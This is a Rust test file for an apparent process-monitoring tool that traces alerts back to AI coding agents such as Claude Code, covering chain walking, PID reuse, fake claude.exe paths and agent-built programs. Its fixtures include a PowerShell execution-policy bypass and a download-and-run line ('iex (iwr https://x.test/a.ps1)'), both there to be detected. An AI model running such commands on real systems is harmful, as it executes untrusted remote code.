//! Attribution: chain walking, exited parents, pid reuse, trust spoofing and
//! agent-built programs.

use std::path::Path;
use std::time::Duration;

use sweeploom_core::{ProcessKey, ProcessSnapshot};

use super::*;
use crate::watch::fixtures::{Bench, Build, at, proc};
use crate::watch::types::{Alert, Severity};

pub(super) const CLAUDE: &str = r"%L%\Claude-Data\claude_1\claude-code\2.1.341\claude.exe";
pub(super) const CMD: &str = r"C:\Windows\System32\cmd.exe";
pub(super) const PS: &str = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
pub(super) const BYPASS: &str =
    "powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command x";

/// Started secs before the fixture clock: parents must start before children.
pub(super) fn aged(mut process: ProcessSnapshot, secs: u64) -> ProcessSnapshot {
    let started = at(0) - Duration::from_secs(secs);
    process.key = ProcessKey::new(process.pid, Some(started));
    process.started_at = Some(started);
    process
}

pub(super) fn claude(exe: &str) -> ProcessSnapshot {
    let mut claude = aged(proc(10, "claude.exe", Some(exe)), 9000);
    claude.cwd = Some(r"C:\Users\demo\Documents\GitHub\MyProjects".into());
    claude
}

/// claude.exe > cmd.exe > powershell.exe with a policy-bypass command line.
pub(super) fn tree(claude_exe: &str) -> Vec<ProcessSnapshot> {
    let claude = claude(claude_exe);
    let shell = aged(proc(11, "cmd.exe", Some(CMD)), 8000).child_of(&claude);
    let ps = aged(proc(12, "powershell.exe", Some(PS)), 7000)
        .cmd(BYPASS)
        .child_of(&shell);
    vec![claude, shell, ps]
}

pub(super) fn cmdline(bench: &Bench) -> Vec<&Alert> {
    bench.alerts("app.cmdline")
}

#[test]
fn a_trusted_claude_code_chain_is_info_with_its_whole_chain() {
    let mut bench = Bench::new();
    bench.sample(0, &tree(CLAUDE));
    let alerts = cmdline(&bench);
    assert_eq!(alerts.len(), 1);
    let alert = alerts[0];
    assert_eq!(alert.severity, Severity::Info);
    let origin = alert.origin.as_ref().expect("attributed");
    assert!(origin.trusted && !origin.built);
    assert_eq!(origin.tool, "Claude Code");
    assert_eq!(origin.pid, 10);
    let names: Vec<&str> = origin.chain.iter().map(|l| l.name.as_str()).collect();
    assert_eq!(names, ["powershell.exe", "cmd.exe", "claude.exe"]);
    assert_eq!(origin.chain[0].trust, Trust::System);
    assert_eq!(origin.chain[2].trust, Trust::Signed);
    assert_eq!(origin.chain[2].publisher.as_deref(), Some("Anthropic, PBC"));
    let chip = origin.chip(Path::new(r"C:\Users\demo"));
    assert!(
        chip.starts_with("Started by Claude Code (PID 10, "),
        "{chip}"
    );
    assert!(chip.contains("MyProjects"), "{chip}");
}

#[test]
fn ancestry_survives_a_parent_that_exited() {
    let mut bench = Bench::new();
    let all = tree(CLAUDE);
    bench.sample(0, &all);
    // cmd.exe exits; the OS no longer reports powershell's parent.
    let mut ps = all[2].clone();
    ps.parent = None;
    bench.sample(5, &[all[0].clone(), ps]);
    let origin = cmdline(&bench)[0].origin.clone().expect("attributed");
    assert_eq!(origin.chain.len(), 3);
    assert!(!origin.chain[1].alive, "cmd.exe is known to have exited");
    assert!(origin.trusted);
}

#[test]
fn a_reused_pid_is_never_taken_for_the_dead_parent() {
    let mut bench = Bench::new();
    let all = tree(CLAUDE);
    bench.sample(0, &all);
    // claude.exe and cmd.exe exit; a stranger later gets cmd's pid, and a
    // pid-only lookup would make it powershell's parent.
    let mut stranger = proc(11, "evil.exe", Some(r"%L%\Temp\evil.exe"));
    let late = at(0) + Duration::from_secs(60);
    stranger.key = ProcessKey::new(11, Some(late));
    stranger.started_at = Some(late);
    let ps = all[2].clone().child_of(&stranger);
    bench.sample(5, &[stranger, ps]);
    let lineage = &bench.watch.mem.lineage;
    let chain = lineage.chain(all[2].key);
    let names: Vec<&str> = chain.iter().map(|(_, n)| n.name.as_str()).collect();
    assert_eq!(names, ["powershell.exe", "cmd.exe", "claude.exe"]);
    assert!(crate::watch::lineage::plausible(all[1].key, all[2].key));
    assert!(lineage.len() >= 4);
}

#[test]
fn a_fake_claude_is_not_trusted_and_the_alert_keeps_its_severity() {
    for fake in [
        r"%L%\Temp\claude.exe",
        r"~\Downloads\claude.exe",
        r"%L%\Claude-Data\claude_1\claude-code\unsigned\claude.exe",
    ] {
        let mut bench = Bench::new();
        bench.sample(0, &tree(fake));
        let alert = cmdline(&bench)[0];
        assert_eq!(alert.severity, Severity::Medium, "{fake}");
        let origin = alert.origin.as_ref().expect("still names the session");
        assert!(!origin.trusted, "{fake}");
        assert_eq!(origin.chain[2].trust, Trust::Unknown, "{fake}");
        let chip = origin.chip(Path::new(r"C:\Users\demo"));
        assert!(
            chip.starts_with("Started by unverified Claude Code"),
            "{chip}"
        );
    }
}

#[test]
fn agent_and_stranger_runs_of_one_program_stay_separate_alerts() {
    let mut bench = Bench::new();
    let mut all = tree(CLAUDE);
    let other = aged(proc(20, "agent.exe", Some(r"%R%\x\agent.exe")), 9000);
    let ps = aged(proc(21, "powershell.exe", Some(PS)), 7000)
        .cmd(BYPASS)
        .child_of(&other);
    all.extend([other, ps]);
    bench.sample(0, &all);
    let mut severities: Vec<Severity> = cmdline(&bench).iter().map(|a| a.severity).collect();
    severities.sort();
    assert_eq!(severities, [Severity::Info, Severity::Medium]);
}

#[test]
fn download_and_run_keeps_its_severity_inside_a_session() {
    let mut bench = Bench::new();
    let mut all = tree(CLAUDE);
    all[2] = all[2]
        .clone()
        .cmd("powershell -c \"iex (iwr https://x.test/a.ps1)\"");
    bench.sample(0, &all);
    let alert = cmdline(&bench)[0];
    assert_eq!(alert.severity, Severity::High);
    assert!(alert.origin.as_ref().is_some_and(|o| o.trusted));
}

#[test]
fn a_program_built_in_the_agent_scratch_folder_is_session_activity() {
    let stkh = r"%L%\Temp\claude\s\1\scratchpad\bj\tgt-stk\prod\stkh.exe";
    let mut all = tree(CLAUDE);
    all[2] = aged(proc(12, "powershell.exe", Some(PS)), 7000).child_of(&all[1]);
    let built = aged(proc(13, "stkh.exe", Some(stkh)), 6000)
        .child_of(&all[2])
        .runtime(120);
    all.push(built);
    let mut bench = Bench::new();
    bench.sample(0, &all);
    let alert = bench.alerts("app.temp_exe")[0];
    assert_eq!(alert.severity, Severity::Info);
    let origin = alert.origin.as_ref().expect("attributed");
    assert!(origin.built && origin.trusted);
    assert_eq!(origin.chain[0].trust, Trust::Built);
    // Without a session above it, the folder alone earns no trust.
    let alone = proc(13, "stkh.exe", Some(stkh)).runtime(120);
    let mut bench = Bench::new();
    bench.sample(0, &[alone]);
    let alert = bench.alerts("app.temp_exe")[0];
    assert_eq!(alert.severity, Severity::Low);
    let origin = alert.origin.as_ref().expect("folder noted");
    assert!(origin.built && !origin.trusted);
    assert_eq!(
        origin.chip(Path::new("~")),
        "Built in an agent's work folder"
    );
}

#[test]
fn work_folders_need_depth_and_scratch_names() {
    let places = crate::watch::places::Places::demo();
    let project = r"c:\users\demo\documents\github\myprojects";
    let home = r"c:\users\demo";
    assert!(agent_dir(
        r"c:\users\demo\documents\github\myprojects\x\a.exe",
        &places,
        &[project]
    ));
    assert!(!agent_dir(
        r"c:\users\demo\downloads\a.exe",
        &places,
        &[home, "c:"]
    ));
    assert!(agent_dir(
        r"c:\users\demo\appdata\local\temp\claude\a.exe",
        &places,
        &[]
    ));
    assert!(agent_dir(r"c:\src\app\target\debug\a.exe", &places, &[]));
    assert!(agent_dir(
        r"c:\src\app\target\x86_64-pc-windows-gnu\release\a.exe",
        &places,
        &[]
    ));
    // Only cargo's own layout counts, not any name that contains "target".
    for path in [
        r"c:\users\demo\downloads\untargeted\a.exe",
        r"c:\users\demo\downloads\bittarget\a.exe",
        r"c:\users\demo\downloads\target\a.exe",
        r"c:\users\demo\downloads\target\debug",
    ] {
        assert!(!agent_dir(path, &places, &[]), "{path}");
    }
    assert!(!agent_dir(
        r"c:\users\demo\appdata\local\temp\x\a.exe",
        &places,
        &[]
    ));
}
